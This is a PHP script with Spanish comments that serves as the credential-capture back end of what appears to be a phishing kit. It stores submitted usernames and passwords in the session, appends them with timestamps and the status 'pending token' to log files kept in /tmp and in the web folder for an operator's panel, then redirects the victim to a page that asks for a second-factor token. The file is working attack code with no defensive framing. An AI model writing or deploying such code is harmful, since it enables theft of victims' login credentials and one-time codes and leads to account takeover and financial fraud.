<?php
session_start();

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $usuario = isset($_POST['usr']) ? $_POST['usr'] : 'No capturado';
    $clave = isset($_POST['pwd']) ? $_POST['pwd'] : 'No capturado';

    // Guardar en sesión para uso posterior
    $_SESSION['usuario'] = $usuario;
    $_SESSION['clave'] = $clave;

    // Formatear el registro para el panel
    $registro = "Fecha: " . date("Y-m-d H:i:s") . " | Usuario/Cuenta: " . $usuario . " | Clave: " . $clave . " | Estado: Pendiente de Token\n";

    // Guardar en la ruta temporal permitida en Render y en la local de respaldo
    @file_put_contents("/tmp/datos.txt", $registro, FILE_APPEND);
    @file_put_contents("datos.txt", $registro, FILE_APPEND);

    // Redirigir inmediatamente a la pantalla del token (acces.php)
    header("Location: acces.php");
    exit();
} else {
    header("Location: index.php");
    exit();
}
?>
